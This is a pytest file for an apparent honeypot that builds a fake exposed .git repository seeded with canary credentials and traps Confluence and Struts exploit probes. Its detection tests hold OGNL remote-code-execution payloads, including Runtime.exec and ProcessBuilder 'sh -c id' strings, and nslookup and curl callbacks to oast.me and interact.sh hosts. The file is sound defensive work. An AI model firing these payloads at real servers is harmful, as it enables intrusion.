    assert sha == hashlib.sha1(raw).hexdigest()


def test_git_tree_entry_packs_mode_name_and_binary_sha():
    entry = tbenv._git_tree_entry("100644", "README.md", "1" * 40)
    assert entry.startswith(b"100644 README.md\x00")
    assert entry[-20:] == bytes.fromhex("1" * 40)


def test_format_secrets_yaml_embeds_aws_canary():
    body = tbenv._format_secrets_yaml({"aws": {
        "awsAccessKeyId": "AKIAFAKEYAML01",
        "awsSecretAccessKey": "yamlSecret",
        "awsSessionToken": "yamlTok",
        "awsExpiration": "2030-01-01T00:00:00Z",
    }})
    assert "access_key_id: AKIAFAKEYAML01" in body
    assert "session_token: yamlTok" in body
    assert body.startswith("# config/secrets.yml")


def test_format_secrets_yaml_tolerates_missing_aws():
    # Not expected in practice, but the function must not crash.
    body = tbenv._format_secrets_yaml({})
    assert "access_key_id:" in body  # placeholder line still present


def test_build_fake_repo_produces_expected_layout_and_sha_linkage():
    import zlib
    secrets_body = tbenv._format_secrets_yaml({"aws": {
        "awsAccessKeyId": "AKIATESTREPO",
        "awsSecretAccessKey": "x", "awsSessionToken": "y", "awsExpiration": "z",
    }})
    files, meta = tbenv._build_fake_repo(secrets_body)

    # The minimum surface a git-dumper walks. Keys are lowercased so
    # lookups via extract_git_path() (which returns a lowercase key) match
    # regardless of the case a scanner uses on the wire.
    for required in ("/.git/head", "/.git/config", "/.git/refs/heads/main",
                     "/.git/packed-refs", "/.git/info/refs", "/.git/logs/head"):
        assert required in files, required

    # refs/heads/main + packed-refs both reference the commit SHA.
    assert meta["commitSha"] in files["/.git/refs/heads/main"].decode()
    assert meta["commitSha"] in files["/.git/packed-refs"].decode()

    # `/.git/` root serves an autoindex listing (top fake-git-miss key
    # historically); it must reference the canonical top-level entries
    # so scanners walking the listing find the same paths we serve.
    index_body = files["/.git/"].decode()
    assert "Index of /.git" in index_body
    for entry in ("HEAD", "config", "packed-refs", "objects/", "refs/",
                  "hooks/", "info/", "logs/"):
        assert f'href="{entry}"' in index_body, entry

    # The secrets blob object exists at its hashed path and decompresses
    # to a body that still carries the canary.
    secrets_path = f"/.git/objects/{meta['secretsBlobSha'][:2]}/{meta['secretsBlobSha'][2:]}"
    assert secrets_path in files
    raw = zlib.decompress(files[secrets_path])
    assert raw.startswith(b"blob ")
    assert b"AKIATESTREPO" in raw

    # Commit object references the root tree sha.
    commit_path = f"/.git/objects/{meta['commitSha'][:2]}/{meta['commitSha'][2:]}"
    commit_raw = zlib.decompress(files[commit_path])
    assert commit_raw.startswith(b"commit ")
    assert f"tree {meta['rootTreeSha']}".encode() in commit_raw


# --- /.git/config URL embeds Tracebit canary (git-config-canary) ---


def test_fake_git_config_url_embeds_canary_credential(monkeypatch):
    # With no operator override, the URL userinfo is the Tracebit AWS key
    # pair — so a scraper that only reads /.git/config still walks away
    # with a live canary.
    monkeypatch.setattr(tbenv, "FAKE_GIT_REMOTE_URL", "")
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    config = files["/.git/config"].decode()
    assert "url = https://AKIAFAKEEXAMPLE01:" in config
    # '/' '+' '=' in the secret are percent-encoded so downstream URL
    # parsers don't choke.
    assert "wJalrXUtnFEMI%2FK7MDENG%2FbPxRfiCYEXAMPLEKEY" in config
    assert "@github.com/internal/tools.git" in config


def test_fake_git_config_url_respects_operator_override(monkeypatch):
    # If the operator pins FAKE_GIT_REMOTE_URL, it's used verbatim.
    monkeypatch.setattr(tbenv, "FAKE_GIT_REMOTE_URL", "git@corp.example:myrepo.git")
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    config = files["/.git/config"].decode()
    assert "url = git@corp.example:myrepo.git" in config
    # No canary leaked in the URL when an override is set.
    assert "AKIAFAKEEXAMPLE01" not in config


def test_fake_git_config_url_falls_back_when_canary_missing(monkeypatch):
    # If Tracebit returns a response without AWS creds, we must not emit
    # a malformed URL — fall back to a static SSH URL.
    monkeypatch.setattr(tbenv, "FAKE_GIT_REMOTE_URL", "")
    secrets_body = tbenv._format_secrets_yaml({})
    files, _meta = tbenv._build_fake_repo(secrets_body, {})
    config = files["/.git/config"].decode()
    assert "url = git@github.com:internal/tools.git" in config


# --- extract_git_path: prefix + case-insensitive coverage ---


@pytest.mark.parametrize("path,expected", [
    # Direct /.git/ access
    ("/.git/config", "/.git/config"),
    ("/.git/HEAD", "/.git/head"),
    ("/.git/refs/heads/main", "/.git/refs/heads/main"),
    # Root pointers
    ("/.git", "/.git/"),
    ("/.git/", "/.git/"),
    # Case variants
    ("/.GIT/CONFIG", "/.git/config"),
    ("/.Git/Config", "/.git/config"),
    ("/.gIt/cOnFiG", "/.git/config"),
    # Prefixed-app variants (app deployed at subpath)
    ("/login/.git/config", "/.git/config"),
    ("/project/.git/HEAD", "/.git/head"),
    ("/api/.git/index", "/.git/index"),
    ("/backend/.git/refs/heads/main", "/.git/refs/heads/main"),
    # Nested prefix
    ("/a/b/c/.git/config", "/.git/config"),
    # Case-variant inside a prefix
    ("/Login/.GiT/CoNfIg", "/.git/config"),
])
def test_extract_git_path_recognises_git_requests(path, expected):
    assert tbenv.extract_git_path(path) == expected


@pytest.mark.parametrize("path", [
    "/",
    "/.env",
    "/.gitignore",
    "/.gitconfig",
    "/.git-credentials",
    "/gitconfig",
    "/foo/bar",
    "",
    # `.git` as part of a filename segment, not a directory
    "/.gitlab-ci.yml",
    # Decoy — must require actual `/.git/` substring
    "/gitrepo/config",
])
def test_extract_git_path_ignores_non_git_requests(path):
    assert tbenv.extract_git_path(path) is None


# --- /.git/index placeholder ---


def test_fake_git_index_is_valid_dirc_header():
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    index = files["/.git/index"]
    # Signature + version 2 + entry count 0 + 20 zero bytes (trailer slot).
    assert index.startswith(b"DIRC")
    assert index[4:8] == b"\x00\x00\x00\x02"
    assert index[8:12] == b"\x00\x00\x00\x00"
    assert len(index) == 32


def test_fake_git_credentials_leaf_embeds_gitlab_canary():
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    body = files["/.git/credentials"].decode("utf-8")
    assert body.startswith("https://deploybot42:")
    assert "p%40ssCanaryValue" in body
    assert "@gitlab.canary.example" in body


# --- /.git plumbing files a real repo always ships (COMMIT_EDITMSG, ---
# --- ORIG_HEAD, FETCH_HEAD, alternate refs, remote-tracking refs) ---


def test_fake_git_repo_ships_commit_editmsg_orig_head_fetch_head():
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    # COMMIT_EDITMSG holds the last commit message (newline-terminated).
    assert files["/.git/commit_editmsg"].decode("utf-8") == (
        tbenv.FAKE_GIT_COMMIT_MESSAGE + "\n"
    )
    # ORIG_HEAD points at the same commit as the live ref.
    assert files["/.git/orig_head"].decode("utf-8") == meta["commitSha"] + "\n"
    # FETCH_HEAD records the commit + remote-branch annotation. The double-tab
    # is the canonical empty middle column git emits for the ref we asked for.
    fetch_head = files["/.git/fetch_head"].decode("utf-8")
    assert fetch_head.startswith(meta["commitSha"] + "\t\tbranch 'main' of ")
    assert fetch_head.endswith("\n")


def test_fake_git_repo_serves_master_alias_and_remote_tracking_refs():
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    sha = meta["commitSha"]
    # `master` co-located as an alias of `main` — both branch names get
    # enumerated by scanners, so both must resolve.
    assert files["/.git/refs/heads/master"].decode("utf-8") == sha + "\n"
    # Remote-tracking refs: HEAD is symbolic, leaf refs hold the commit.
    assert files["/.git/refs/remotes/origin/head"] == b"ref: refs/remotes/origin/main\n"
    assert files["/.git/refs/remotes/origin/main"].decode("utf-8") == sha + "\n"
    assert files["/.git/refs/remotes/origin/master"].decode("utf-8") == sha + "\n"
    # Matching reflogs so a scanner that walks logs/refs/* sees consistent
    # state with the refs themselves.
    for key in (
        "/.git/logs/refs/heads/master",
        "/.git/logs/refs/remotes/origin/head",
        "/.git/logs/refs/remotes/origin/main",
        "/.git/logs/refs/remotes/origin/master",
    ):
        body = files[key].decode("utf-8")
        assert sha in body, key


def test_fake_git_repo_ships_canonical_sample_hooks():
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    # Every name in the hook set lands at a `.sample` path with a
    # non-trivial shell-shaped body. Returning 404 on any one of these is a
    # cheap fingerprint for "this is a hand-rolled fake repo".
    # Canonical git template ships 14 (`applypatch-msg` … `update`); we
    # additionally ship the `post-*` hooks scanner enumeration dictionaries
    # walk (`post-commit`, `post-receive`, `post-checkout`, `post-merge`,
    # `post-rewrite`) — those are common at orgs that wire CI through them,
    # so a real exposed repo plausibly carries them.
    canonical_template_hooks = {
        "applypatch-msg", "commit-msg", "fsmonitor-watchman", "post-update",
        "pre-applypatch", "pre-commit", "pre-merge-commit", "pre-push",
        "pre-rebase", "pre-receive", "prepare-commit-msg",
        "push-to-checkout", "sendemail-validate", "update",
    }
    assert canonical_template_hooks <= set(tbenv._FAKE_GIT_HOOK_NAMES)
    extra_hooks = {
        "post-commit", "post-receive", "post-checkout", "post-merge",
        "post-rewrite",
    }
    assert extra_hooks <= set(tbenv._FAKE_GIT_HOOK_NAMES)
    for hook_name in tbenv._FAKE_GIT_HOOK_NAMES:
        body = files[f"/.git/hooks/{hook_name}.sample"]
        assert body.startswith(b"#!/bin/sh\n"), hook_name
        assert hook_name.encode("utf-8") in body, hook_name
        # Defensive: the body must not regress to a one-line stub.
        assert body.count(b"\n") >= 5, hook_name


def test_fake_git_repo_covers_common_branch_refs():
    """Scanner enumeration dictionaries walk `refs/heads/<branch>` for
    common branch names (`develop`, `staging`, `production`, …) — a 404
    on every one of them while `main` / `master` return 200 is a strong
    "this is a synthesized fake repo" tell."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    sha = meta["commitSha"]
    for branch in tbenv._FAKE_GIT_EXTRA_BRANCHES:
        for key in (
            f"/.git/refs/heads/{branch}",
            f"/.git/refs/remotes/origin/{branch}",
            f"/.git/logs/refs/heads/{branch}",
            f"/.git/logs/refs/remotes/origin/{branch}",
        ):
            assert key in files, f"missing fake-git surface: {key}"
            assert sha in files[key].decode("utf-8"), key


def test_fake_git_repo_covers_common_tag_refs():
    """Scanner enumeration dictionaries walk `refs/tags/<name>` for common
    release-cadence tag names (`v1.0`, `v1.1`, `v0.1`, `latest`, …) after
    the branch heads — any real repo with a published release ships these.
    A 404 on every one of them while `refs/heads/main` returns 200 is a
    consistency tell that the tree was hand-synthesized without the
    tagging plumbing a real release cycle produces."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    sha = meta["commitSha"]
    assert set(tbenv._FAKE_GIT_TAG_REFS) >= {"v1.0", "v1.1", "latest"}
    for tag in tbenv._FAKE_GIT_TAG_REFS:
        key = f"/.git/refs/tags/{tag}"
        assert key in files, f"missing fake-git tag ref: {key}"
        # Lightweight tag: bare commit-sha ref, newline-terminated.
        assert files[key].decode("utf-8") == sha + "\n", key


def test_fake_git_repo_writes_tag_reflog_for_every_tag_ref():
    """`git tag <name>` writes an entry into `.git/logs/refs/tags/<name>`.
    Scanners walk that path after `refs/tags/<name>`; a repo that returns
    a tag ref but 404s on its reflog is asymmetric — a "someone hand-
    dropped a ref file without going through `git tag`" tell. Every tag
    ref must have a matching reflog leaf, mirroring how branches get
    both `refs/heads/<b>` and `logs/refs/heads/<b>`."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    sha = meta["commitSha"]
    for tag in tbenv._FAKE_GIT_TAG_REFS:
        key = f"/.git/logs/refs/tags/{tag}"
        assert key in files, f"missing fake-git tag reflog: {key}"
        # Reflog line shape is `<zero-sha> <commit-sha> <author> <ts> <tz>\t<msg>\n`;
        # the important assertions are non-empty body containing the commit sha
        # (so `git log <tag>` from a client that walks the reflog resolves) and
        # matching what the branch-side reflog writes.
        line = files[key].decode("utf-8")
        assert sha in line, key
        assert line == files["/.git/logs/refs/heads/main"].decode("utf-8"), (
            f"tag reflog for {tag} diverges from branch reflog shape"
        )


def test_fake_git_logs_refs_tags_autoindex_lists_every_tag():
    """Scanners walking `/.git/logs/refs/tags/` follow the autoindex links
    to `/.git/logs/refs/tags/<tag>`; every listed link must resolve to a
    served reflog leaf, otherwise the click-through 404 is itself a
    "not a real repo" tell. Parallels the existing branches autoindex
    test."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    index = files["/.git/logs/refs/tags/"].decode("utf-8")
    for tag in tbenv._FAKE_GIT_TAG_REFS:
        assert f'href="{tag}"' in index, tag
        assert f"/.git/logs/refs/tags/{tag}" in files, tag
    # Parent `logs/refs/` autoindex must also advertise the `tags/`
    # subdirectory now that its leaves exist — otherwise scanners walking
    # the parent listing miss it entirely.
    logs_refs_index = files["/.git/logs/refs/"].decode("utf-8")
    assert 'href="tags/"' in logs_refs_index


def test_fake_git_repo_ships_info_plumbing_files():
    """`.git/info/attributes`, `.git/info/sparse-checkout`, and
    `.git/info/packs` are enumerated after `.git/info/exclude`. Empty
    (or comment-only) bodies are valid resting states on a real repo —
    the fingerprint check is that the file exists at all, not that it
    has non-trivial content."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    # `attributes`: comment header + a couple of plausible patterns.
    attrs = files["/.git/info/attributes"].decode("utf-8")
    assert attrs.startswith("# ")
    assert "text=auto" in attrs
    # `sparse-checkout`: empty is a valid resting state.
    assert files["/.git/info/sparse-checkout"] == b""
    # `packs`: empty for a repo with only loose objects (matches
    # `/.git/objects/info/packs` already shipped).
    assert files["/.git/info/packs"] == b""


def test_fake_git_repo_covers_stash_and_wip_refs():
    """`refs/stash` + `logs/refs/stash` are present in any repo with a
    saved stash; the git-wip extension adds `refs/wip/index/...` and
    `refs/wip/wtree/...`. Scanners enumerate both — covering them
    closes a measurable miss-rate gap."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    sha = meta["commitSha"]
    assert sha in files["/.git/refs/stash"].decode("utf-8")
    assert sha in files["/.git/logs/refs/stash"].decode("utf-8")
    for branch in ("main", "master", *tbenv._FAKE_GIT_EXTRA_BRANCHES):
        for key in (
            f"/.git/refs/wip/index/refs/heads/{branch}",
            f"/.git/refs/wip/wtree/refs/heads/{branch}",
        ):
            assert sha in files[key].decode("utf-8"), key


def test_fake_git_hook_body_is_not_verbatim_git_template():
    # We deliberately do *not* ship git's GPL-licensed template bodies —
    # they would force GPL on Flux. The stub must be our own short prose.
    body = tbenv._fake_git_hook_body("pre-commit").decode("utf-8")
    assert "Redistribution" not in body
    assert "Linus Torvalds" not in body
    # Sanity: the standard git template phrases never appear.
    assert "An example hook script to verify what is about to be committed" not in body


def test_fake_git_repo_serves_subdirectory_autoindexes():
    """Scanners walk `/.git/<subdir>/` as part of tree enumeration; a 404
    on a subdirectory index is a "not real / restricted" tell just like a
    404 on `/.git/` itself. Every subdirectory that has enumerable leaves
    must render as an autoindex."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    required_indexes = (
        "/.git/hooks/",
        "/.git/info/",
        "/.git/refs/",
        "/.git/refs/heads/",
        "/.git/refs/tags/",
        "/.git/refs/remotes/",
        "/.git/refs/remotes/origin/",
        "/.git/refs/wip/",
        "/.git/refs/wip/index/",
        "/.git/refs/wip/wtree/",
        "/.git/refs/wip/index/refs/",
        "/.git/refs/wip/wtree/refs/",
        "/.git/refs/wip/index/refs/heads/",
        "/.git/refs/wip/wtree/refs/heads/",
        "/.git/objects/",
        "/.git/objects/info/",
        "/.git/objects/pack/",
        "/.git/logs/",
        "/.git/logs/refs/",
        "/.git/logs/refs/heads/",
        "/.git/logs/refs/tags/",
        "/.git/logs/refs/remotes/",
        "/.git/logs/refs/remotes/origin/",
        "/.git/branches/",
    )
    for key in required_indexes:
        assert key in files, key
        body = files[key].decode("utf-8")
        # Trimmed leading `/` so H1 always reads "Index of /.git..." for
        # every listing regardless of nesting depth.
        expected_h1 = key.rstrip("/") if key != "/.git/" else "/.git"
        assert f"Index of {expected_h1}" in body, key
        assert "Parent Directory" in body, key


def test_fake_git_autoindex_child_links_match_served_leaves():
    """The rendered subdirectory autoindex must link to every leaf we
    actually answer — otherwise a scanner following the listing would
    fetch a link and get 404, which itself is a "not real" tell.

    Guards against silent drift between the autoindex link table and
    the `files` map (e.g. adding a new branch to _FAKE_GIT_EXTRA_BRANCHES
    without extending the /refs/heads/ index)."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)

    # /.git/refs/heads/ must link every branch we actually serve as a ref.
    heads_index = files["/.git/refs/heads/"].decode("utf-8")
    for branch in ("main", "master", *tbenv._FAKE_GIT_EXTRA_BRANCHES):
        assert f'href="{branch}"' in heads_index, branch
        assert f"/.git/refs/heads/{branch}" in files, branch

    # /.git/hooks/ must link every hook sample file we ship.
    hooks_index = files["/.git/hooks/"].decode("utf-8")
    for hook_name in tbenv._FAKE_GIT_HOOK_NAMES:
        entry = f"{hook_name}.sample"
        assert f'href="{entry}"' in hooks_index, entry
        assert f"/.git/hooks/{entry}" in files, entry

    # /.git/refs/tags/ must link every tag we ship.
    tags_index = files["/.git/refs/tags/"].decode("utf-8")
    for tag in tbenv._FAKE_GIT_TAG_REFS:
        assert f'href="{tag}"' in tags_index, tag
        assert f"/.git/refs/tags/{tag}" in files, tag


def test_fake_git_autoindex_bodies_use_html_shape():
    """Autoindex bodies must be the Apache/nginx `autoindex on` shape a
    scanner's fingerprint check expects — HTML with a `?C=N;O=D` sort
    link and an <hr> above and below the <a> table. Fixed the wire
    shape so scanners hashing the response against known Apache/nginx
    autoindex signatures stay engaged."""
    secrets_body = tbenv._format_secrets_yaml(FAKE_TRACEBIT)
    files, _meta = tbenv._build_fake_repo(secrets_body, FAKE_TRACEBIT)
    body = files["/.git/hooks/"].decode("utf-8")
    assert body.startswith("<!DOCTYPE HTML PUBLIC")
    assert "?C=N;O=D" in body
    assert body.count("<hr>") == 2


# --- _close_http_session lifecycle ---


async def test_close_http_session_closes_lazy_session():
    # Prime a session, then verify cleanup hook closes it and clears the global.
    session = await tbenv._get_http_session()
    assert not session.closed
    await tbenv._close_http_session(None)
    assert session.closed
    assert tbenv._http_session is None


async def test_close_http_session_is_safe_when_nothing_opened():
    # Reset, then call cleanup with no prior session — must not raise.
    tbenv._http_session = None
    await tbenv._close_http_session(None)
    assert tbenv._http_session is None


# --- /confirm-credentials ---
#
# Tracebit's dashboard only marks an issued canary as "active / deployed"
# once /confirm-credentials is POSTed with its confirmationId. Without
# this, the active-key list stays at whatever was confirmed manually
# (the symptom the user noticed: only 3 active SSH keys despite many
# id_rsa hits). These tests pin down extraction, dispatch, and the
# wiring from issue_credentials.


def test_extract_confirmation_ids_finds_aws_ssh_and_http():
    ids = tbenv._extract_confirmation_ids(FAKE_TRACEBIT)
    assert set(ids) == {"conf-aws-1", "conf-ssh-1", "conf-gup-1", "conf-gc-1"}


def test_extract_confirmation_ids_skips_missing_or_malformed():
    # Empty / non-dict / missing top-level keys — no ids, no exceptions.
    assert tbenv._extract_confirmation_ids({}) == []
    assert tbenv._extract_confirmation_ids(None) == []
    assert tbenv._extract_confirmation_ids("not a dict") == []
    # Block present but the confirmation id is missing or wrong shape.
    assert tbenv._extract_confirmation_ids({"aws": {"awsAccessKeyId": "x"}}) == []
    assert tbenv._extract_confirmation_ids({"ssh": {"sshConfirmationId": ""}}) == []
    assert tbenv._extract_confirmation_ids({"http": {"x": {"confirmationId": None}}}) == []


async def test_schedule_confirmations_fires_one_task_per_id(monkeypatch):
    """_schedule_confirmations creates one create_task per extracted id,
    each calling confirm_credential. Drains the tasks via asyncio.sleep
    so the test is deterministic."""
    seen: list[str] = []

    async def fake_confirm(confirmation_id):
        seen.append(confirmation_id)

    monkeypatch.setattr(tbenv, "confirm_credential", fake_confirm)
    tbenv._schedule_confirmations(FAKE_TRACEBIT)
    # Yield to the event loop so the scheduled tasks run.
    for _ in range(3):
        import asyncio
        await asyncio.sleep(0)
    assert set(seen) == {"conf-aws-1", "conf-ssh-1", "conf-gup-1", "conf-gc-1"}


async def test_schedule_confirmations_no_running_loop_is_silent():
    """Called from a sync context (no loop) — must not raise. Lets us
    keep _schedule_confirmations safe to call from anywhere without
    extra guards at the caller."""
    # Run inside a thread without an event loop.
    import asyncio as _asyncio
    import threading

    errors: list[BaseException] = []

    def runner():
        try:
            tbenv._schedule_confirmations(FAKE_TRACEBIT)
        except BaseException as exc:  # pragma: no cover — failure path
            errors.append(exc)

    t = threading.Thread(target=runner)
    t.start()
    t.join(timeout=1.0)
    assert errors == [], f"unexpected raise: {errors!r}"
    _ = _asyncio  # keep import grouped with the other asyncio uses


class _FakeResp:
    def __init__(self, payload, *, status=200):
        self._payload = payload
        self.status = status
        self.raised = False

    async def __aenter__(self):
        return self

    async def __aexit__(self, *_a):
        return False

    def raise_for_status(self):
        self.raised = True

    async def json(self):
        return self._payload


class _FakeSession:
    def __init__(self):
        self.posts: list[tuple[str, dict]] = []
        self.issue_payload: dict | None = None

    def post(self, url, *, json=None, headers=None):
        self.posts.append((url, json))
        if "confirm-credentials" in url:
            return _FakeResp(None, status=204)
        return _FakeResp(self.issue_payload)


async def test_issue_credentials_posts_confirm_for_each_canary_type(monkeypatch):
    """End-to-end: issue_credentials returns the response and schedules a
    /confirm-credentials POST for every confirmationId in it. This is the
    bug fix — issued SSH keys (and aws / http canaries) now show up as
    active in the Tracebit dashboard."""
    fake = _FakeSession()
    fake.issue_payload = FAKE_TRACEBIT

    async def get_session():
        return fake

    monkeypatch.setattr(tbenv, "_get_http_session", get_session)
    monkeypatch.setattr(tbenv, "API_KEY", "test-key")

    result = await tbenv.issue_credentials(
        request_id="req-1",
        client_ip="203.0.113.50",
        host="trap.example",
        user_agent="curl/8",
        path="/.env",
        proto="https",
    )
    assert result is FAKE_TRACEBIT

    # Drain the scheduled fire-and-forget confirmations.
    import asyncio
    for _ in range(5):
        await asyncio.sleep(0)

    issue_calls = [body for url, body in fake.posts if url.endswith("/issue-credentials")]
    confirm_calls = [body for url, body in fake.posts if url.endswith("/confirm-credentials")]
    assert len(issue_calls) == 1
    assert {body["id"] for body in confirm_calls} == {
        "conf-aws-1", "conf-ssh-1", "conf-gup-1", "conf-gc-1",
    }


async def test_confirm_credential_skips_when_api_key_missing(monkeypatch):
    """No API_KEY → no POST. Mirrors the existing dispatch-time gating
    so tests that null out API_KEY don't accidentally trigger network."""
    posted: list[str] = []

    class _Recorder:
        def post(self, url, **_):
            posted.append(url)
            return _FakeResp(None)

    async def get_session():
        return _Recorder()

    monkeypatch.setattr(tbenv, "_get_http_session", get_session)
    monkeypatch.setattr(tbenv, "API_KEY", "")
    await tbenv.confirm_credential("conf-x")
    assert posted == []


async def test_confirm_credential_swallows_network_errors(monkeypatch):
    """Confirmation is best-effort — a Tracebit outage must not raise
    out of the fire-and-forget task and crash the worker."""
    import aiohttp as _aiohttp

    class _BoomResp:
        async def __aenter__(self):
            raise _aiohttp.ClientConnectionError("connection refused")

        async def __aexit__(self, *_a):
            return False

    class _BoomSession:
        def post(self, *_a, **_kw):
            return _BoomResp()

    async def get_session():
        return _BoomSession()

    monkeypatch.setattr(tbenv, "_get_http_session", get_session)
    monkeypatch.setattr(tbenv, "API_KEY", "test-key")
    # Must return None without raising.
    assert await tbenv.confirm_credential("conf-x") is None


# --- Method handling ---


async def test_dispatch_rejects_unsupported_methods(flux_client):
    """PUT / DELETE / etc. short-circuit to 405. Prevents confused logging
    downstream and stops tarpit/canary logic from running on odd verbs."""
    resp = await flux_client.put("/anything", data=b"x")
    assert resp.status == 405


async def test_dispatch_logs_rejected_methods(flux_client):
    """A rejected method must still leave a row. The gate fronts every
    trap, so anything it turns away is invisible otherwise — including
    PUT-delivered exploitation of the CVEs the traps imitate."""
    resp = await flux_client.put("/SDK/webLanguage", data=b"x")
    assert resp.status == 405
    last = _log_entries(flux_client.log_path)[-1]
    assert last["result"] == "method-not-allowed"
    assert last["status"] == 405
    assert last["method"] == "PUT"
    assert last["path"] == "/SDK/webLanguage"


async def test_dispatch_rejected_method_response_is_unchanged(flux_client):
    """Logging the rejection must not alter what the client sees — same
    status, same bytes as before the log line was added."""
    resp = await flux_client.delete("/anything")
    assert resp.status == 405
    assert await resp.read() == b"method not allowed\n"


# --- Confluence trap (CVE-2022-26134 OGNL RCE bait) ---


def test_confluence_enabled_by_default():
    assert tbenv.CONFLUENCE_ENABLED


def test_confluence_default_paths_cover_observed_probes():
    for path in (
        "/pages/createpage-entervariables.action",
        "/confluence/pages/createpage-entervariables.action",
        "/wiki/pages/createpage-entervariables.action",
        "/pages/doenterpagevariables.action",
        "/templates/editor-preload-container",
        "/users/user-dark-features",
        "/login.action",
    ):
        assert tbenv.is_confluence_path(path), f"expected match: {path}"


def test_confluence_path_matches_url_encoded_ognl_in_path():
    # Canonical CVE-2022-26134 path shape — URL-encoded OGNL expression
    # as the first path segment.
    encoded = "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22nslookup%20abc.oast.me%22%29%7D/"
    assert tbenv.is_confluence_path(encoded)
    # Raw (decoded) shape, in case nginx normalises it for us.
    assert tbenv.is_confluence_path("/${@java.lang.Runtime@getRuntime().exec(\"id\")}/")


def test_confluence_path_non_match():
    for path in (
        "/",
        "/index.html",
        "/.env",
        "/pages/",  # too generic
        "/wiki/",   # too generic, no action
        "/pages/foo.html",
    ):
        assert not tbenv.is_confluence_path(path), f"unexpected match: {path}"


def test_confluence_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "CONFLUENCE_ENABLED", False)
    assert not tbenv.is_confluence_path("/pages/createpage-entervariables.action")
    assert not tbenv.is_confluence_path("/${@java.lang.Runtime@getRuntime().exec(\"id\")}/")


def test_confluence_has_ognl_indicators():
    assert tbenv._confluence_has_ognl(
        "/${@java.lang.Runtime@getRuntime().exec(\"x\")}/", "", "",
    )
    assert tbenv._confluence_has_ognl(
        "/%24%7b%40java.lang.runtime%40getruntime%28%29.exec/", "", "",
    )
    assert tbenv._confluence_has_ognl(
        "/pages/createpage-entervariables.action",
        "",
        '${@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec("id"))}',
    )
    assert not tbenv._confluence_has_ognl("/login.action", "", "")
    assert not tbenv._confluence_has_ognl("/pages/", "os_username=admin", "")


def test_confluence_has_ognl_detects_struts_s2_payloads():
    # Apache Struts S2-053/S2-061/S2-066 redirect:${...ProcessBuilder...} shape
    # carried in the query string. The `#`-rooted OGNL variable form drives the
    # xwork.MethodAccessor#denyMethodExecution=false bypass.
    raw_query = (
        "redirect:${#a=(new java.lang.ProcessBuilder(new java.lang.String[]"
        "{'sh','-c','id'})).start(),#b=#a.getInputStream(),#c=new java.io"
        ".InputStreamReader(#b)}"
    )
    assert tbenv._confluence_has_ognl("/index.action", raw_query, "")
    encoded_query = (
        "redirectAction%3A%24%7B%23context%5B%22xwork.MethodAccessor"
        ".denyMethodExecution%22%5D%3Dfalse%2C%23f%3D%23%5FmemberAccess"
    )
    assert tbenv._confluence_has_ognl("/index.action", encoded_query, "")
    # Body-carried variant (some scanners POST the OGNL instead of GET).
    assert tbenv._confluence_has_ognl(
        "/login.action", "",
        "method:#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,#res=...",
    )


def test_confluence_default_paths_include_bare_index_action():
    assert tbenv.is_confluence_path("/index.action")
    assert tbenv.is_confluence_path("/login.action")


def test_confluence_extract_oast_callback_url_encoded():
    payload = (
        "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22"
        "nslookup%20d7o9gl5q3g2u7gjrcdmgdpjnby6nsjaud.oast.me%22%29%7D/"
    )
    assert (
        tbenv._extract_oast_callback(payload)
        == "d7o9gl5q3g2u7gjrcdmgdpjnby6nsjaud.oast.me"
    )


def test_confluence_extract_oast_callback_multi_family():
    for hostname in (
        "abcd.oast.me",
        "abcd.interact.sh",
        "abcd.dnslog.cn",
        "deadbeef.burpcollaborator.net",
    ):
        text = f'curl http://{hostname}/x'
        assert tbenv._extract_oast_callback(text) == hostname


def test_confluence_extract_oast_callback_no_match():
    assert tbenv._extract_oast_callback("") == ""
    assert tbenv._extract_oast_callback("not a callback") == ""
    # Domain has to be the actual TLD — `notoast.me` is its own TLD-eq,
    # `oast.me` must follow a leading label.
    assert tbenv._extract_oast_callback("oast.me") == ""


def test_render_confluence_login_html_shape():
    body = tbenv.render_confluence_login_html("conf.example", "7.18.1").decode("utf-8")
    assert "Confluence" in body
    assert "7.18.1" in body
    assert "conf.example" in body
    assert "/dologin.action" in body
    assert "atl_token" in body


